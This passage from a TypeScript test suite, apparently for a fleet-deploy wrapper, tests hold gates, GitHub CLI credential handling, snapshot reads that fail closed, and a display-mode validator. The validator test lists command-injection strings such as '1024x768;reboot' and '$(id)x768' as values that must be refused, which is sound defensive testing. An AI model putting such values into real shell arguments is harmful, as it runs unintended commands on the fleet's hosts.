    { local: "17", refusal: null }, "the file v0.9.0 ships");
  assert.deepEqual(readLocalProtocol({ readFile: only("protocol-version.mjs"), declaration: CLONELESS }),
    { local: "17", refusal: null }, "the name older layer tags ship");
  const { local, refusal } = readLocalProtocol({ readFile: only("neither.ts"), declaration: CLONELESS });
  assert.equal(local, null);
  assert.match(refusal ?? "", /is not checked out at packages\/nvda-worker.*holds none of protocol-version\.ts, protocol-version\.mjs/);
});

test("#3761: only a MISSING clone is refused -- any other read failure is rethrown, not read as 'no clone'", () => {
  const denied = () => { throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" }); };
  assert.throws(() => readLocalProtocol({ readFile: denied, declaration: CLONELESS }), /EACCES/);
});

test("#3761: guardProtocolChange exits 3 on a missing clone, before it asks the control plane anything", async () => {
  const exits: number[] = [];
  const spoke: string[] = [];
  const write = process.stdout.write.bind(process.stdout);
  process.stdout.write = ((chunk: string) => { spoke.push(String(chunk)); return true; }) as typeof process.stdout.write;
  try {
    await guardProtocolChange("deploy.yml", {
      readLocal: () => readLocalProtocol({ readFile: absent, declaration: CLONELESS }),
      readFleet: () => { throw new Error("must not ssh to the control plane with nothing to compare"); },
      exit: (code) => { exits.push(code); },
    });
  } finally { process.stdout.write = write; }
  assert.deepEqual(exits, [3]);
  assert.match(spoke.join(""), /^REFUSING deploy\.yml: the worker layer "nvda-worker" is not checked out/);
});

test("#3761: with a clone present, guardProtocolChange goes on to ask the control plane, in the FLEET's words and not the clone's", async () => {
  const spoke: string[] = [];
  const write = process.stdout.write.bind(process.stdout);
  process.stdout.write = ((chunk: string) => { spoke.push(String(chunk)); return true; }) as typeof process.stdout.write;
  let asked = 0;
  try {
    await guardProtocolChange("deploy.yml", {
      readLocal: () => ({ local: "21", refusal: null }),
      readFleet: () => { asked += 1; return { workers: [], refusal: "no inventory on the control plane" }; },
      exit: () => {},
    });
  } finally { process.stdout.write = write; }
  assert.equal(asked, 1, "the missing-clone refusal must not fire when the clone is there");
  assert.match(spoke.join(""), /^REFUSING deploy\.yml: could not learn which boxes/);
  assert.doesNotMatch(spoke.join(""), /not checked out/);
});

test("#3761: no other playbook reads the layer at all -- sleep.yml and provision-role.yml cannot move the protocol", async () => {
  const never = () => { throw new Error("must not be read"); };
  await guardProtocolChange("sleep.yml", { readLocal: never, readFleet: never, exit: never });
  await guardProtocolChange("provision-role.yml", { readLocal: never, readFleet: never, exit: never });
});

// --- #1839: a fleet-hold sequence refuses fleet:deploy/fleet:provision unless each holding row is named ---
//
// #1767 and #1768 both wrote "holding fleet:deploy for this whole span" in a row comment, and an ordinary
// merge cadence deployed straight through it -- twice. Nothing that runs a deploy reads row comments.
// This is the same shape #1313 already solved one gate over (a HOLD nobody names is a hold nobody honours,
// and a name for something that is not held must be refused rather than silently accepted), so these tests
// largely mirror #1313's own ACCEPTANCE tests above, field for field.

test("#1839: Fleet-hold-until: parses bare and under a heading, and requires seconds", () => {
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-09-22T04:00:00Z"), "2026-09-22T04:00:00Z");
  assert.equal(fleetHoldUntil("## Fleet-hold-until: 2026-09-22T04:00:00Z"), "2026-09-22T04:00:00Z",
    "#1822's exact trap one field over: a headed field must not read as absent");
  assert.equal(fleetHoldUntil("some prose\nFleet-hold-until: 2026-09-22T04:00:00Z\nmore prose"),
    "2026-09-22T04:00:00Z");
  assert.equal(fleetHoldUntil(null), null);
  assert.equal(fleetHoldUntil(undefined), null);
  assert.equal(fleetHoldUntil("no field here at all"), null);
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-09-22T04:00Z"), null,
    "no seconds -- a malformed field is not a hold, it fails OPEN rather than half-parsing");
  assert.equal(fleetHoldUntil("Fleet-hold-until: tomorrow"), null);
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-09-22T04:00:00Z a11y-worker-2,a11y-worker-3"),
    "2026-09-22T04:00:00Z", "#928: a trailing worker list still leaves the timestamp readable");
});

test("#1839: a digit-shaped but non-existent calendar date fails open, rather than being silently repaired to a LATER one", () => {
  // reviewer, #1841: `Date.parse("2026-02-31T04:00:00Z")` returns 2026-03-03 rather than NaN -- the wrong
  // direction of error for a HOLD (a typo would silently EXTEND the window rather than clearing it).
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-02-31T04:00:00Z"), null, "February has no 31st");
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-02-29T04:00:00Z"), null, "2026 is not a leap year");
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2024-02-29T04:00:00Z"), "2024-02-29T04:00:00Z", "2024 IS a leap year -- must not over-refuse a real date");
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-04-31T04:00:00Z"), null, "April has 30 days");
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-13-01T04:00:00Z"), null, "there is no month 13");
  assert.equal(fleetHoldUntil("Fleet-hold-until: 2026-01-00T04:00:00Z"), null, "there is no day 0");
});

test("#1839: activeFleetHolds compares PARSED time, not lexical text -- the trap a timestamp sets that a date does not", () => {
  // "T10:30Z" sorts AFTER "T10:30:15Z" lexically ('Z' > ':'), which would read a hold expiring at :15 as
  // still live at :20 if compared as text. fleetHoldUntil already refuses the no-seconds shape outright,
  // but the comparison itself must still be by parsed time -- two full timestamps three seconds apart are
  // adjacent lexically too, and only a parse tells them apart correctly under a millisecond `now`.
  const until = "2026-09-21T10:30:15Z";
  const justBefore = Date.parse("2026-09-21T10:30:14.900Z");
  const justAfter = Date.parse("2026-09-21T10:30:15.100Z");
  assert.equal(activeFleetHolds([{ number: 1, body: `Fleet-hold-until: ${until}` }], justBefore).length, 1,
    "still held one hundred ms before the horizon");
  assert.equal(activeFleetHolds([{ number: 1, body: `Fleet-hold-until: ${until}` }], justAfter).length, 0,
    "cleared one hundred ms after it");
});

test("#1839: activeFleetHolds returns only unexpired rows, and ignores a body with no field", () => {
  const now = Date.parse("2026-09-21T12:00:00Z");
  const issues = [
    { number: 1768, body: "holding fleet:deploy\nFleet-hold-until: 2026-09-21T22:00:00Z" },
    { number: 1700, body: "Fleet-hold-until: 2026-09-21T06:00:00Z" }, // already in the past
    { number: 1701, body: "no hold field on this row" },
  ];
  assert.deepEqual(activeFleetHolds(issues, now),
    [{ number: 1768, until: "2026-09-21T22:00:00Z", workers: [] }],
    "workers: [] -- #928's own back-compat default, this row names none so it still holds the whole fleet");
});

// --- #928 (ceo's ruling, point 2): a Fleet-hold-until row may name its OWN workers rather than the fleet ---

test("#928: fleetHoldWorkers reads the trailing comma-separated list, and [] when the line names none", () => {
  assert.deepEqual(fleetHoldWorkers("Fleet-hold-until: 2026-09-27T04:00:00Z"), []);
  assert.deepEqual(fleetHoldWorkers("Fleet-hold-until: 2026-09-27T04:00:00Z a11y-worker-2"), ["a11y-worker-2"]);
  assert.deepEqual(
    fleetHoldWorkers("Fleet-hold-until: 2026-09-27T04:00:00Z a11y-worker-2,a11y-worker-3"),
    ["a11y-worker-2", "a11y-worker-3"]);
  assert.deepEqual(fleetHoldWorkers("## Fleet-hold-until: 2026-09-27T04:00:00Z a11y-worker-12"), ["a11y-worker-12"],
    "a headed field parses the same as a bare one, matching fleetHoldUntil's own rule");
  assert.deepEqual(fleetHoldWorkers(null), []);
  assert.deepEqual(fleetHoldWorkers("no field here at all"), []);
});

test("#928: a malformed worker list fails the WHOLE line open, same direction as a malformed timestamp", () => {
  const garbled = "Fleet-hold-until: 2026-09-27T04:00:00Z not-a-worker-name";
  assert.equal(fleetHoldUntil(garbled), null, "the timestamp does not half-parse past a garbled tail");
  assert.deepEqual(fleetHoldWorkers(garbled), [], "and the worker reader agrees: this line is not a hold at all");
});

test("#928: fleetHoldReachesTarget -- unscoped reaches every target, scoped reaches only its own workers", () => {
  assert.equal(fleetHoldReachesTarget([], "a11y-worker-9"), true, "unscoped: back-compat, holds the whole fleet");
  assert.equal(fleetHoldReachesTarget([], undefined), true, "unscoped, no --limit either");
  assert.equal(fleetHoldReachesTarget(["a11y-worker-2"], undefined), true,
    "no --limit means the operation's own target IS the fleet, which overlaps any scoped hold");
  assert.equal(fleetHoldReachesTarget(["a11y-worker-2"], "a11y_workers"), true,
    "the whole-fleet group name is the same target as no --limit at all");
  assert.equal(fleetHoldReachesTarget(["a11y-worker-2"], "a11y-worker-2"), true, "exact overlap");
  assert.equal(fleetHoldReachesTarget(["a11y-worker-2"], "a11y-worker-3,a11y-worker-2"), true,
    "overlap with one of several named targets");
  assert.equal(fleetHoldReachesTarget(["a11y-worker-2"], "a11y-worker-9"), false, "disjoint: does not reach");
});

test("#928: sequenceHoldGate drops a hold whose named workers do not overlap this operation's --limit", () => {
  const scoped = [{ number: 2114, until: "2026-09-27T22:00:00Z", workers: ["a11y-worker-2", "a11y-worker-3"] }];
  const disjoint = sequenceHoldGate({ chosen: "deploy.yml", holds: scoped, allowHold: [], limitFlag: "a11y-worker-9" });
  assert.equal(disjoint.refusal, null, "a deploy limited to a worker the hold does not name must proceed");

  const overlap = sequenceHoldGate({ chosen: "deploy.yml", holds: scoped, allowHold: [], limitFlag: "a11y-worker-2" });
  assert.match(String(overlap.refusal), /held by #2114 until 2026-09-27T22:00:00Z \(a11y-worker-2, a11y-worker-3\)/,
    "a deploy that reaches a named worker still refuses, and names the workers it is protecting");

  const wholeFleet = sequenceHoldGate({ chosen: "deploy.yml", holds: scoped, allowHold: [] });
  assert.ok(wholeFleet.refusal, "no --limit means the whole fleet, which overlaps any scoped hold");
});

test("#928: an unscoped hold still refuses every target, exactly as before this field existed", () => {
  const unscoped = [{ number: 1768, until: "2026-09-21T22:00:00Z", workers: [] }];
  for (const limitFlag of [undefined, "a11y-worker-9", "a11y-worker-2,a11y-worker-3"]) {
    const { refusal } = sequenceHoldGate({ chosen: "deploy.yml", holds: unscoped, allowHold: [], limitFlag });
    assert.ok(refusal, `limitFlag=${limitFlag} must still be refused by an unscoped hold`);
  }
});

test("#1839: --allow-hold is repeatable, which flagValue is not", () => {
  assert.deepEqual(allowHoldNumbers(["--playbook=deploy.yml", "--allow-hold=1768", "--allow-hold=1767"]), [1768, 1767]);
  assert.deepEqual(allowHoldNumbers(["--playbook=deploy.yml"]), []);
});

const ONE_HOLD = [{ number: 1768, until: "2026-09-21T22:00:00Z" }];

test("#1839 ACCEPTANCE 1: an active hold with no --allow-hold refuses, naming the row and its horizon", () => {
  for (const chosen of ["deploy.yml", "provision-role.yml"]) {
    const { refusal, notice } = sequenceHoldGate({ chosen, holds: ONE_HOLD, allowHold: [] });
    assert.ok(refusal, `${chosen} must refuse an active fleet-hold sequence`);
    assert.match(String(refusal), /held by #1768 until 2026-09-21T22:00:00Z/, String(refusal));
    assert.equal(notice, null);
  }
});

test("#1839 ACCEPTANCE 2 (MUTATION): declare a hold, a deploy refuses; clear the hold, a deploy proceeds", () => {
  // "declare a hold": a row is holding the fleet.
  const held = sequenceHoldGate({ chosen: "deploy.yml", holds: ONE_HOLD, allowHold: [] });
  assert.ok(held.refusal, "a declared hold must refuse the deploy");

  // "clear the hold" the way the mechanism actually clears -- no row it can no longer see, because either
  // its horizon passed (activeFleetHolds would no longer return it) or the row closed (readFleetGatedIssues
  // would no longer return it, `--state open`). Both collapse to the same input at this pure layer: no holds.
  const cleared = sequenceHoldGate({ chosen: "deploy.yml", holds: [], allowHold: [] });
  assert.equal(cleared.refusal, null, "a cleared hold must let the deploy proceed");
  assert.equal(cleared.notice, null, "and say nothing extra when there was never anything to proceed past");
});

test("#1839 ACCEPTANCE 3: --allow-hold naming only a DIFFERENT row still refuses the real one", () => {
  const wrongName = sequenceHoldGate({ chosen: "deploy.yml", holds: ONE_HOLD, allowHold: [1767] });
  assert.match(String(wrongName.refusal), /refusing --allow-hold=1767: not held \(the hold is #1768\)/, String(wrongName.refusal));
});

test("#1839 ACCEPTANCE 4: --allow-hold naming the held row dispatches, and says what it proceeds past", () => {
  const named = sequenceHoldGate({ chosen: "provision-role.yml", holds: ONE_HOLD, allowHold: [1768] });
  assert.equal(named.refusal, null, String(named.refusal));
  assert.match(String(named.notice), /proceeding past a fleet-hold sequence: #1768/);
});

test("#1839 ACCEPTANCE 5: --allow-hold=<a row that is not holding anything> is refused by number", () => {
  const stray = sequenceHoldGate({ chosen: "deploy.yml", holds: ONE_HOLD, allowHold: [1768, 9999] });
  assert.match(String(stray.refusal), /refusing --allow-hold=9999: not held \(the hold is #1768\)/, String(stray.refusal));
  const nothingHeld = sequenceHoldGate({ chosen: "deploy.yml", holds: [], allowHold: [9999] });
  assert.match(String(nothingHeld.refusal), /refusing --allow-hold=9999: no row holds the fleet/);
});

test("#1839: only deploy and provision are gated -- repair paths are not blocked, and do not take --allow-hold", () => {
  for (const chosen of ["recover.yml", "sleep.yml", "collect-logs.yml"]) {
    assert.deepEqual(sequenceHoldGate({ chosen, holds: ONE_HOLD, allowHold: [] }), { refusal: null, notice: null },
      `${chosen} acts on boxes already in trouble, or on nothing that changes what a box runs, so a hold must not block it`);
    assert.match(String(sequenceHoldGate({ chosen, holds: ONE_HOLD, allowHold: [1768] }).refusal),
      /only deploy\.yml and provision-role\.yml and patch\.yml read the fleet-hold gate/);
  }
});

test("#1839: no hold at all, and no flag, dispatches exactly as today", () => {
  assert.deepEqual(sequenceHoldGate({ chosen: "deploy.yml", holds: [], allowHold: [] }), { refusal: null, notice: null });
  assert.ok(sequenceHoldGate({ chosen: "deploy.yml", holds: ONE_HOLD, allowHold: [] }).refusal,
    "and the control: the same playbook DOES refuse an active hold, so the line above is not passing because nothing refuses");
});

/** COMMENTS STRIPPED, #1204's own reason: commenting the call out IS the mutation a prose search agrees with. */
test("#1839: main() CALLS the fleet-hold gate, before the control plane is asked to move", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8")
    .replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  const mainBody = source.slice(source.indexOf("async function main() {"));
  assert.match(mainBody, /await enforceSequenceHold\(chosen, \{ limitFlag \}\)/,
    "a perfect gate that no run reaches refuses nothing, and #928's own narrowing needs this operation's --limit");
  assert.ok(mainBody.indexOf("await enforceSequenceHold(") < mainBody.indexOf("moveControlPlane({"),
    "the gate must run before the control plane's checkout moves");
  assert.match(source, /"--allow-hold="/, "the flag guard must know the flag, or refuseUnknownFlags kills the run first");
  assert.match(source, /"issue", "list", "--state", "open", "--label", "fleet-gated"/,
    "scoped to the same population #1839's own open-check query used");
});

test("#1839: a gh failure refuses rather than reading as no hold -- \"could not ask\" is not \"may proceed\"", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8");
  const start = source.indexOf("async function enforceSequenceHold(");
  assert.ok(start > -1, "enforceSequenceHold must exist");
  const body = source.slice(start, source.indexOf("\n}\n", start));
  assert.match(body, /catch \(error\)/, "a gh failure must be caught, not left to crash the whole run uncaught");
  assert.match(body, /fleetHoldReadRefusal\(/,
    "enforceSequenceHold must fail CLOSED on a gh error, matching every other gate in this file "
    + "(protocolGuardVerdict, gateFleet) rather than silently deploying through an unreachable GitHub");
  assert.match(body, /process\.exit\(2\)/, "the catch branch must actually exit refusing, not just print and fall through");
});

// #1875: the control plane's gh credential -- ceo's ruling of 2026-09-22 on that row.
const GH_UNAUTHENTICATED = "To get started with GitHub CLI, please run:  gh auth login\n"
  + "Alternatively, populate the GH_TOKEN environment variable with a GitHub API authentication token.\n";

test("the refusal keeps gh's own reason, else the error's first line", () => {
  const expired = fleetHoldReadRefusal({ chosen: "provision-role.yml",
    error: { message: "Command failed: gh issue list", stderr: "HTTP 401: Bad credentials (https://api.github.com/graphql)\n" } });
  assert.match(expired, /^REFUSING provision-role\.yml: .*\(HTTP 401: Bad credentials.*Could not ask is not may proceed\.$/);
  const noStderr = fleetHoldReadRefusal({ chosen: "deploy.yml", error: { message: "spawnSync gh ENOENT\nmore" } });
  assert.match(noStderr, /\(spawnSync gh ENOENT\)/);
});

// A11-831: where `gh` has no credential the rows are read unauthenticated. A rejected credential never is.
/** A read whose `gh` fails as `failure` says, counting the unauthenticated reads it then makes. */
async function readAfterGhFails(failure: { code?: string; stderr?: string; }, env: NodeJS.ProcessEnv = { PATH: "/usr/bin" }) {
  const repos: string[] = [];
  const run = (() => { throw Object.assign(new Error("Command failed: gh issue list"), failure); }) as never;
  const readWithoutCredential = async (repo: string) => { repos.push(repo); return [{ number: 7, body: "public" }]; };
  const read = readFleetGatedIssues({ env, run, readWithoutCredential });
  return { read, repos, rows: await read.catch(() => null) };
}

test("A11-831: gh with no login, or no gh at all, reads the rows without a credential", async () => {
  for (const failure of [{ stderr: GH_UNAUTHENTICATED }, { code: "ENOENT" }]) {
    const { rows, repos } = await readAfterGhFails(failure);
    assert.deepEqual(rows, [{ number: 7, body: "public" }], JSON.stringify(failure));
    assert.deepEqual(repos, ["a11ign/a11ign"]);
  }
});

// gh's own 401 text, which also names `gh auth login`.
const GH_REJECTED = "HTTP 401: Bad credentials (https://api.github.com/graphql)\nTry authenticating with:  gh auth login\n";

test("A11-831: a rejected credential, or an explicit GH_TOKEN, is a refusal and never a fallback", async () => {
  for (const { failure, env } of [
    { failure: { stderr: GH_REJECTED }, env: { PATH: "/usr/bin" } },
    { failure: { stderr: GH_UNAUTHENTICATED }, env: { GH_TOKEN: "set-by-caller" } },
    { failure: { code: "ENOENT" }, env: { GH_TOKEN: "set-by-caller" } },
  ]) {
    const { read, repos } = await readAfterGhFails(failure, env);
    await assert.rejects(read, /Command failed: gh issue list/);
    assert.deepEqual(repos, [], JSON.stringify({ failure, env }));
  }
});

test("A11-831: neither former reader of the dead token file names it", () => {
  for (const file of ["./fleet-playbook.ts", "./gate-heartbeat.ts"]) {
    assert.doesNotMatch(readFileSync(new URL(file, import.meta.url), "utf8"), /gh-token/, file);
  }
});

// #5307: from control's own checkout the read asked `a11ign/control`, which has issues disabled, so every write play
// refused before reaching the plane. The argv is what gh is shown, so that is what this pins.
test("#5307: the hold read names the repository its rows live in, whichever checkout runs the play", async () => {
  const argvs: string[][] = [];
  const run = ((_cmd: string, args: string[]) => { argvs.push(args); return "[]"; }) as never;
  await readFleetGatedIssues({ env: { PATH: "/usr/bin" }, run });
  assert.equal(argvs.length, 1, "one read, one gh call");
  const repo = argvs[0].indexOf("--repo");
  assert.notEqual(repo, -1, `gh must be told the repository: ${argvs[0].join(" ")}`);
  assert.equal(argvs[0][repo + 1], "a11ign/a11ign");
});

// #5575: a manager's list is read from the gate's snapshot. The host's `gh` refuses a manager's `issue list --json body`
// on stderr BEFORE any call, and the refusal is followed to the snapshot, which FAILS CLOSED three ways (stale, a row
// without labels, a fleet-gated row without its body). These drive `readFleetGatedIssues` through its injected `run`
// and `readSnapshot`; the manager stub is the only thing that ever answers "this is a manager".
const MANAGER_LIST_REFUSAL = "gh: refusing 'issue list' for a manager with '--json body': a manager's list is read from the gate's snapshot, not the API\n";
const MINUTE_MS = 60_000;
const SNAPSHOT_BOUND_MINUTES = 15;

/** gh as the host's wrapper runs it for a manager: refused on stderr, no call made. */
function managerGh(): typeof execFileSync {
  return (() => { throw Object.assign(new Error("Command failed: gh issue list"), { stderr: MANAGER_LIST_REFUSAL }); }) as never;
}

/** The snapshot `gate-snapshot-read rows --json` prints, as `readSnapshot` returns it. */
function snapshotOf(rows: { number: number; labels: string[] | null; body: string | null; }[], ageMs = MINUTE_MS): never {
  return { ageMs, rows } as never;
}

const managerEnv = { env: { PATH: "/usr/bin" }, run: managerGh() };

/** What `enforceSequenceHold` prints when the read throws; fails the test when the read returns instead. */
async function refusalFrom(read: () => Promise<unknown>): Promise<string> {
  try {
    await read();
  } catch (error) {
    return fleetHoldReadRefusal({ chosen: "deploy.yml", error: error as never });
  }
  throw new Error("the read was expected to refuse, and it returned");
}

test("#5575 (a): a manager's read with a fresh snapshot and no fleet-gated row is an empty list, not a refusal", async () => {
  const rows = await readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([{ number: 5101, labels: ["lane:any"], body: "no hold" }]) });
  assert.deepEqual(rows, []);
});

test("#5575 (b): a manager's snapshot older than its bound is could-not-ask, with its age on the line; the bound itself is fresh", async () => {
  const fresh = await readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([], SNAPSHOT_BOUND_MINUTES * MINUTE_MS) });
  assert.deepEqual(fresh, [], `${SNAPSHOT_BOUND_MINUTES} min old is still within the bound`);
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([], (SNAPSHOT_BOUND_MINUTES + 1) * MINUTE_MS) }));
  assert.match(line, /could not ask/);
  assert.match(line, /the gate's snapshot is 16 min old, past its 15 min bound/);
  assert.match(line, /Could not ask is not may proceed\.$/);
});

test("#5575 (c): a manager's fresh snapshot with a live Fleet-hold-until row refuses as a hold", async () => {
  const rows = await readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([{ number: 5101, labels: ["fleet-gated"], body: "Fleet-hold-until: 2099-01-01T00:00:00Z" }]) });
  assert.deepEqual(rows, [{ number: 5101, body: "Fleet-hold-until: 2099-01-01T00:00:00Z" }]);
  const { refusal } = sequenceHoldGate({ chosen: "deploy.yml", holds: activeFleetHolds(rows, Date.now()), allowHold: [] });
  assert.match(refusal ?? "", /a fleet-hold sequence is active/);
  assert.match(refusal ?? "", /held by #5101 until 2099-01-01T00:00:00Z/);
});

test("#5575 (d): any other caller runs the live read with the same argv as before, and never opens the snapshot", async () => {
  const argvs: string[][] = [];
  let snapshotReads = 0;
  const run = ((_cmd: string, args: string[]) => { argvs.push(args); return "[]"; }) as never;
  await readFleetGatedIssues({ env: { PATH: "/usr/bin" }, run, readSnapshot: () => { snapshotReads += 1; return snapshotOf([]); } });
  assert.deepEqual(argvs, [["issue", "list", "--state", "open", "--label", "fleet-gated", "--json", "number,body", "--limit", "100", "--repo", "a11ign/a11ign"]]);
  assert.equal(snapshotReads, 0, "a caller the wrapper did not refuse must not be routed to the snapshot");
});

test("#5575 (d): another gh refusal from a non-manager still propagates, and never reads the snapshot", async () => {
  let snapshotReads = 0;
  const run = (() => { throw Object.assign(new Error("Command failed: gh issue list"), { stderr: GH_REJECTED }); }) as never;
  const line = await refusalFrom(() => readFleetGatedIssues({ env: { PATH: "/usr/bin" }, run, readSnapshot: () => { snapshotReads += 1; return snapshotOf([]); } }));
  assert.equal(snapshotReads, 0);
  assert.match(line, /could not ask/);
});

test("#5575 (e): an unreadable snapshot is could-not-ask, in the words the refusal already uses", async () => {
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => { throw Object.assign(new Error("Command failed: node gate-snapshot-read.ts"), { stderr: "no snapshot store at /x\n" }); } }));
  assert.match(line, /^REFUSING deploy\.yml: could not ask whether a fleet-hold sequence is active \(no snapshot store at \/x\)\. Could not ask is not may proceed\.$/);
});

test("#5575 (f): a fleet-gated row the snapshot lists without its body is could-not-ask, naming the row, never no-hold", async () => {
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([{ number: 5101, labels: ["fleet-gated"], body: null }]) }));
  assert.match(line, /could not ask/);
  assert.match(line, /fleet-gated #5101 without its body/);
});

test("#5575: a row the snapshot lists without its labels is could-not-ask, since it cannot be told from a fleet-gated one", async () => {
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([{ number: 5102, labels: null, body: "Fleet-hold-until: 2099-01-01T00:00:00Z" }]) }));
  assert.match(line, /could not ask/);
  assert.match(line, /#5102 without its labels/);
});

test("#5575: a row that is not fleet-gated may have no body at all -- only the gated rows must be readable", async () => {
  const rows = await readFleetGatedIssues({ ...managerEnv, readSnapshot: () => snapshotOf([{ number: 5103, labels: ["lane:any"], body: null }]) });
  assert.deepEqual(rows, []);
});

// #5586: a snapshot read that fails names the child's FIRST stderr line. agent-org writes the cause there and the stack below it, so
// the LAST line -- what `fleetHoldReadRefusal` quotes for gh -- is Node's `Node.js v24.21.0` footer and names nothing. These drive the
// REAL `readGateSnapshot` through an injected child, so what the refusal quotes is what the reader made of the child's stderr.
const AGENT_ORG_HOST_LINE = "ProjectDeclarationRefusal: field AGENT_ORG_HOST REFUSED: it is unset, and the checkout it would have guessed, /home/agent, holds no .agent-org/project.json";

/** A snapshot child that exits `status` with `stderr`, as `execFileSync` reports it. */
function snapshotChild(stderr: string, status = 1): typeof execFileSync {
  return (() => { throw Object.assign(new Error("Command failed: agent-org gate-snapshot-read rows"), { status, stderr }); }) as never;
}

test("#5586 (a): a failed snapshot read quotes the child's first stderr line, not Node's footer, and still refuses", async () => {
  const stderr = `${AGENT_ORG_HOST_LINE}\n    at ProjectDeclaration (file:///x.ts:1:1)\n    at main (file:///y.ts:2:2)\n\nNode.js v24.21.0\n`;
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => readGateSnapshot(snapshotChild(stderr)) }));
  assert.match(line, /^REFUSING deploy\.yml: could not ask whether a fleet-hold sequence is active \(agent-org gate-snapshot-read exited 1: "ProjectDeclarationRefusal: field AGENT_ORG_HOST REFUSED: /);
  assert.doesNotMatch(line, /Node\.js v24\.21\.0/);
  assert.match(line, /Could not ask is not may proceed\.$/);
});

test("#5586 (b): a failed snapshot read with nothing on stderr says its exit status and invents no cause", async () => {
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => readGateSnapshot(snapshotChild("", 3)) }));
  assert.equal(line, "REFUSING deploy.yml: could not ask whether a fleet-hold sequence is active (agent-org gate-snapshot-read exited 3 and printed nothing on stderr). Could not ask is not may proceed.");
});

test("#5586 (c): a snapshot read that succeeds is read exactly as before", async () => {
  const stdout = JSON.stringify({ ageMs: MINUTE_MS, rows: [{ number: 5101, labels: ["fleet-gated"], body: "Fleet-hold-until: 2099-01-01T00:00:00Z" }] });
  const rows = await readFleetGatedIssues({ ...managerEnv, readSnapshot: () => readGateSnapshot((() => stdout) as never) });
  assert.deepEqual(rows, [{ number: 5101, body: "Fleet-hold-until: 2099-01-01T00:00:00Z" }]);
});

test("#5586 (d): a first stderr line longer than the bound is cut at it, and marked cut", async () => {
  const long = `ProjectDeclarationRefusal: ${"x".repeat(400)}`;
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => readGateSnapshot(snapshotChild(`${long}\nNode.js v24.21.0\n`)) }));
  const quoted = /"(ProjectDeclarationRefusal: x+)\.\.\. \(cut\)"/.exec(line);
  assert.ok(quoted, `the cut line is quoted and marked: ${line}`);
  assert.ok(quoted[1].length < long.length, "the quoted line is shorter than the line the child wrote");
  assert.doesNotMatch(line, /Node\.js v24\.21\.0/);
});

test("#5586 (e): a snapshot that exits 0 with unparseable stdout is refused as before", async () => {
  const line = await refusalFrom(() => readFleetGatedIssues({ ...managerEnv, readSnapshot: () => readGateSnapshot((() => "not json") as never) }));
  assert.match(line, /^REFUSING deploy\.yml: could not ask whether a fleet-hold sequence is active \(Unexpected token /);
});

test("#1955: --display-mode is a flag the guard knows, or refuseUnknownFlags kills the run before ansible", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8");
  assert.match(source, /"--display-mode="/,
    "the flag guard must know the flag, or refuseUnknownFlags kills the run first");
});

test("#1955: a display mode is <width>x<height> and digits only -- the shape that makes the -e safe to build", () => {
  for (const bad of ["1024", "1024x", "x768", "1024*768", "1024 x 768", "10x10", "12345x768",
    "1024x768;reboot", "$(id)x768", "1024x768'"]) {
    assert.match(displayModeRefusal({ chosen: "provision-role.yml", limitFlag: "a11y-worker-2",
      displayMode: bad }) ?? "", /^refusing --display-mode=/, bad);
  }
  for (const good of ["800x600", "1024x768", "640x480", "1920x1080", "100x100", "9999x9999"]) {
    assert.match(good, DISPLAY_MODE_PATTERN, good);
  }
});

test("#1955: only provision-role.yml pins the display, so --display-mode on any other playbook refuses", () => {
  for (const chosen of PLAYBOOKS.filter((name) => name !== "provision-role.yml")) {
    assert.match(displayModeRefusal({ chosen, limitFlag: "a11y-worker-2", displayMode: "800x600" }) ?? "",
      /only provision-role\.yml pins the display/, chosen);
  }
});

test("#1955: --display-mode refuses anything but ONE worker, because displayMode is a MUST_MATCH field", () => {
  for (const limitFlag of [undefined, "a11y_workers", "a11y-worker-2,a11y-worker-3", "", "a11y-worker-"]) {
    const refusal = displayModeRefusal({ chosen: "provision-role.yml", limitFlag, displayMode: "800x600" }) ?? "";
    assert.match(refusal, /refusing --display-mode without --limit=<one worker>/, String(limitFlag));
    assert.match(refusal, /MUST_MATCH/, String(limitFlag));
  }
});

test("#1955 CONTROL: the one combination this flag exists to allow is allowed", () => {
  // The positive control for the three refusals above. Without it they prove only that the guard says no,
  // never that the operator has a way through -- which is the state this row is about: a mode task no
  // shipped command could reach.
  assert.equal(displayModeRefusal({ chosen: "provision-role.yml", limitFlag: "a11y-worker-2",
    displayMode: "800x600" }), null);
  assert.equal(displayModeRefusal({ chosen: "provision-role.yml", limitFlag: "a11y-worker-11",
    displayMode: "640x480" }), null);
  // And an operator who names no mode is not refused anything: every other fleet:provision run is unchanged.
  assert.equal(displayModeRefusal({ chosen: "provision-role.yml", limitFlag: undefined,
    displayMode: undefined }), null);
  assert.equal(displayModeRefusal({ chosen: "deploy.yml", limitFlag: undefined, displayMode: undefined }), null);
});

test("#1955: the forwarded -e is the DICT display.yml reads, single-quoted against the remote shell", () => {
  assert.equal(displayModeExtraVars("800x600"),
    ` -e '{"worker_display_mode":{"width":800,"height":600}}'`);
  assert.equal(displayModeExtraVars("1024x768"),
    ` -e '{"worker_display_mode":{"width":1024,"height":768}}'`);
  // No flag, nothing forwarded -- so the default in defaults/main.yml still decides, as it does today.
  assert.equal(displayModeExtraVars(undefined), "");
